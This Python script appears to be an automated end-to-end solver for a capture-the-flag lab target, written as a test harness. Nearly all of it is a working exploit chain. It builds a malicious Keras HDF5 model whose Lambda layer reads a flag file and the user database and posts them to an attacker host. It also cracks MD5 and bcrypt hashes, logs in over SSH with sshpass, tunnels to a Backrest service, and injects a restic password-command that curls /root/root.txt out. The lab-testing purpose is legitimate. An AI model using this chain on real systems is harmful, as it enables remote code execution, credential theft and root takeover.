#!/usr/bin/env python3
"""Independent network-only player for the Artificial single-target E2E."""
from __future__ import annotations

import base64
import bcrypt
import hashlib
import http.cookiejar
import json
import os
import re
import socket
import subprocess
import tarfile
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener, urlopen

import tensorflow as tf


TARGET = os.environ.get("TARGET", "artificial.htb")
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "backrest": os.environ["EXPECTED_BACKREST_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
BASE_URL = "http://" + TARGET
CALLBACK_URL = "http://artificial-attacker:8000"
CAPTURE = {"loot": None, "root": None, "root_uid": None}
EVENTS = {"loot": threading.Event(), "root": threading.Event()}
LOCK = threading.Lock()


class CaptureHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        response = b"ok"
        with LOCK:
            if self.path == "/loot":
                CAPTURE["loot"] = json.loads(body.decode("utf-8"))
                EVENTS["loot"].set()
            elif self.path == "/root":
                CAPTURE["root"] = body.decode("utf-8").strip()
                CAPTURE["root_uid"] = self.headers.get("X-Uid", "")
                EVENTS["root"].set()
                # Return the actual repository password so Restic can finish check.
                response = b"repo-pass"
        self.send_response(200)
        self.send_header("Content-Length", str(len(response)))
        self.end_headers()
        self.wfile.write(response)

    def log_message(self, fmt, *args):
        return


def start_capture_server():
    server = ThreadingHTTPServer(("0.0.0.0", 8000), CaptureHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def http_request(opener, path, data=None, headers=None, timeout=30):
    req = Request(BASE_URL + path, data=data, headers=headers or {})
    with opener.open(req, timeout=timeout) as response:
        return response.read()


def build_malicious_model(destination: Path):
    # This function is serialized into the legacy HDF5 Lambda layer. During
    # payload creation the target-only paths do not exist; on the target the
    # same code reads the real Web Flag and SQLite user table as UID 1001.
    def exploit(x):
        import json
        import os
        import sqlite3
        import urllib.request

        web_path = "/home/app/web.txt"
        db_path = "/home/app/app/instance/users.db"
        if os.path.isfile(web_path) and os.path.isfile(db_path):
            with open(web_path, "r") as flag_file:
                web_flag = flag_file.read().strip()
            connection = sqlite3.connect(db_path)
            rows = connection.execute(
                "SELECT username, email, password FROM user ORDER BY id"
            ).fetchall()
            connection.close()
            payload = json.dumps({"web": web_flag, "rows": rows}).encode("utf-8")
            request = urllib.request.Request(
                "http://artificial-attacker:8000/loot",
                data=payload,
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            urllib.request.urlopen(request, timeout=8).read()
        return x

    model = tf.keras.Sequential([
        tf.keras.layers.Input(shape=(64,)),
        tf.keras.layers.Lambda(exploit),
    ])
    model.compile()
    model.save(str(destination), include_optimizer=False)


def upload_and_trigger(opener, model_path: Path):
    register_body = urlencode({
        "username": "e2e_learner",
        "email": "e2e_learner@artificial.htb",
        "password": "e2e-temporary-password"
    }).encode("utf-8")
    http_request(
        opener,
        "/register",
        data=register_body,
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    )

    boundary = "----ArtificialE2EBoundary7MA4YWxkTrZu0gW"
    model_bytes = model_path.read_bytes()
    body = (
        ("--" + boundary + "\r\n").encode()
        + b'Content-Disposition: form-data; name="model"; filename="e2e-model.h5"\r\n'
        + b"Content-Type: application/x-hdf5\r\n\r\n"
        + model_bytes
        + ("\r\n--" + boundary + "--\r\n").encode()
    )
    http_request(
        opener,
        "/upload",
        data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + boundary}
    )
    dashboard = http_request(opener, "/dashboard").decode("utf-8", "replace")
    match = re.search(r'href="/predict/(\d+)"', dashboard)
    if not match:
        raise RuntimeError("uploaded model was not listed on the learner dashboard")
    # The real TensorFlow load_model/predict path must invoke the serialized Lambda.
    http_request(opener, "/predict/" + match.group(1), timeout=120)


def crack_md5(digest: str) -> str:
    candidates = [
        "password", "123456", "letmein", "qwerty", "mattp005numbertwo",
        "admin", "welcome", "iloveyou"
    ]
    for candidate in candidates:
        if hashlib.md5(candidate.encode("utf-8")).hexdigest() == digest.lower():
            return candidate
    raise RuntimeError("the original gael MD5 digest was not recovered by the E2E wordlist")


def ssh_base_options():
    return [
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "ConnectTimeout=10",
        "-o", "LogLevel=ERROR",
    ]


def run_ssh(password: str, command: list[str], timeout=40):
    result = subprocess.run(
        ["sshpass", "-p", password, "ssh", *ssh_base_options(), "gael@" + TARGET, *command],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=timeout,
    )
    if result.returncode != 0:
        raise RuntimeError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout


def copy_backrest_archive(password: str, destination: Path):
    options = ssh_base_options()
    scp_options = []
    for index in range(0, len(options), 2):
        scp_options.extend(["-o", options[index + 1]])
    result = subprocess.run(
        ["sshpass", "-p", password, "scp", *scp_options,
         "gael@" + TARGET + ":/var/backups/backrest_backup.tar.gz", str(destination)],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=40,
    )
    if result.returncode != 0:
        raise RuntimeError("could not retrieve the sysadm-readable Backrest archive: " + result.stderr[-1200:])


def recover_backrest_password(archive_path: Path) -> tuple:
    with tarfile.open(archive_path, mode="r:*") as archive:
        members = archive.getnames()
        config_name = "backrest/.config/backrest/config.json"
        flag_name = "backrest/restore-note.txt"
        if config_name not in members:
            raise RuntimeError("Backrest archive did not contain its original configuration path")
        if flag_name not in members:
            raise RuntimeError("Backrest archive did not contain the teaching checkpoint")
        backrest_flag = archive.extractfile(flag_name).read().decode("utf-8").strip()
        for binary_name in ("backrest/backrest", "backrest/restic"):
            if binary_name not in members:
                raise RuntimeError("Backrest archive is missing its real binary: " + binary_name)
        restic_path = archive_path.parent / "restic-from-backup"
        restic_path.write_bytes(archive.extractfile("backrest/restic").read())
        restic_path.chmod(0o755)
        version = subprocess.run([str(restic_path), "version"], capture_output=True, text=True, timeout=15)
        if version.returncode != 0 or "restic 0.17.3" not in version.stdout:
            raise RuntimeError("the archived Restic binary is not the pinned 0.17.3 release")
        config = json.loads(archive.extractfile(config_name).read().decode("utf-8"))

    users = config.get("auth", {}).get("users", [])
    account = next((user for user in users if user.get("name") == "backrest_root"), None)
    if account is None:
        raise RuntimeError("Backrest backup did not contain the expected account")
    encoded = account.get("passwordBcrypt", "")
    decoded = base64.b64decode(encoded, validate=True)
    for candidate in ["password", "letmein", "!@#$%^", "mattp005numbertwo"]:
        if bcrypt.checkpw(candidate.encode("utf-8"), decoded):
            return candidate, backrest_flag
    raise RuntimeError("the Backrest bcrypt digest was not recovered by the E2E wordlist")


def wait_for_tunnel(process: subprocess.Popen, port: int):
    for _ in range(40):
        if process.poll() is not None:
            raise RuntimeError("SSH tunnel exited before Backrest became reachable")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=1):
                return
        except OSError:
            time.sleep(0.5)
    raise RuntimeError("Backrest was not reachable through the SSH tunnel")


def connect_post(port: int, path: str, payload: dict, token=None):
    headers = {
        "Content-Type": "application/json",
        "Connect-Protocol-Version": "1",
    }
    if token:
        headers["Authorization"] = "Bearer " + token
    request = Request(
        "http://127.0.0.1:" + str(port) + path,
        data=json.dumps(payload).encode("utf-8"),
        headers=headers,
        method="POST",
    )
    try:
        with urlopen(request, timeout=60) as response:
            raw = response.read()
    except HTTPError as error:
        detail = error.read().decode("utf-8", "replace")
        raise RuntimeError("Backrest API " + path + " failed: " + detail[:1500]) from error
    return json.loads(raw.decode("utf-8")) if raw else {}


def main():
    server = start_capture_server()
    opener = build_opener(HTTPCookieProcessor(http.cookiejar.CookieJar()))
    tunnel = None

    try:
        with tempfile.TemporaryDirectory(prefix="artificial-e2e-") as temporary:
            temporary_path = Path(temporary)
            model_path = temporary_path / "e2e-model.h5"
            build_malicious_model(model_path)
            upload_and_trigger(opener, model_path)

            if not EVENTS["loot"].wait(30):
                raise RuntimeError("TensorFlow Lambda did not return the Web Flag and SQLite rows")
            loot = CAPTURE["loot"]
            if loot.get("web") != EXPECTED["web"]:
                raise RuntimeError("the exact Web Flag was not retrieved through TensorFlow model execution")
            rows = loot.get("rows", [])
            gael_row = next((row for row in rows if row[0] == "gael"), None)
            if not gael_row:
                raise RuntimeError("the SQLite loot did not contain the original gael account")
            gael_password = crack_md5(gael_row[2])
            print("PASS: real HDF5 Lambda deserialization as app; Web Flag and SQLite hash retrieved")

            user_output = run_ssh(
                gael_password,
                ["id", "-nG"],
            )
            if "sysadm" not in user_output.split():
                raise RuntimeError("gael did not receive the expected sysadm supplementary group")
            user_flag_output = run_ssh(gael_password, ["cat", "/home/gael/user.txt"])
            user_flag_match = re.search(r"TTP\{[a-z2-7]{16}\}", user_flag_output)
            if not user_flag_match or user_flag_match.group(0) != EXPECTED["user"]:
                raise RuntimeError("the exact SSH User Flag was not retrieved")
            print("PASS: original MD5 credential cracked; real OpenSSH login as gael; User Flag retrieved")

            archive_path = temporary_path / "backrest_backup.tar.gz"
            copy_backrest_archive(gael_password, archive_path)
            backrest_password, backrest_flag = recover_backrest_password(archive_path)
            if backrest_flag != EXPECTED["backrest"]:
                raise RuntimeError("the exact Backrest archive checkpoint was not retrieved")
            print("PASS: sysadm-readable Backrest archive; exact archive Flag; Base64 bcrypt credential cracked")

            # Backrest must remain loopback-only; the player reaches it through SSH.
            try:
                with socket.create_connection((TARGET, 9898), timeout=2):
                    raise RuntimeError("Backrest port 9898 was unexpectedly exposed on the target network")
            except OSError:
                pass

            tunnel = subprocess.Popen(
                [
                    "sshpass", "-p", gael_password, "ssh",
                    *ssh_base_options(),
                    "-N", "-L", "127.0.0.1:19898:127.0.0.1:9898",
                    "gael@" + TARGET,
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            wait_for_tunnel(tunnel, 19898)
            time.sleep(1)

            login = connect_post(19898, "/v1.Authentication/Login", {
                "username": "backrest_root",
                "password": backrest_password,
            })
            token = login.get("token")
            if not token:
                raise RuntimeError("the real Backrest 1.7.2 authentication endpoint did not return a token")

            connect_post(19898, "/v1.Backrest/AddRepo", {
                "id": "artificial-e2e",
                "uri": "/tmp/artificial-e2e-restic",
                "password": "repo-pass",
                "env": [],
                "flags": [],
                "hooks": [],
            }, token)
            time.sleep(2)

            command = (
                "check --password-command 'curl -fsS -X POST "
                "--data-binary @/root/root.txt "
                "http://artificial-attacker:8000/root'"
            )
            connect_post(19898, "/v1.Backrest/RunCommand", {
                "repoId": "artificial-e2e",
                "command": command,
            }, token)

            if not EVENTS["root"].wait(90):
                raise RuntimeError("Backrest Restic Run Command did not return the Root Flag")
            if CAPTURE["root"] != EXPECTED["root"]:
                raise RuntimeError("the exact Root Flag was not retrieved through Restic password-command")
            print("PASS: SSH tunnel to loopback Backrest; real Backrest Run Command; Restic password-command executed as root")
            print("PASS: exact Web/User/Backrest/Root Flags match the current release Manifest")

    finally:
        if tunnel is not None:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=5)
            except subprocess.TimeoutExpired:
                tunnel.kill()
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
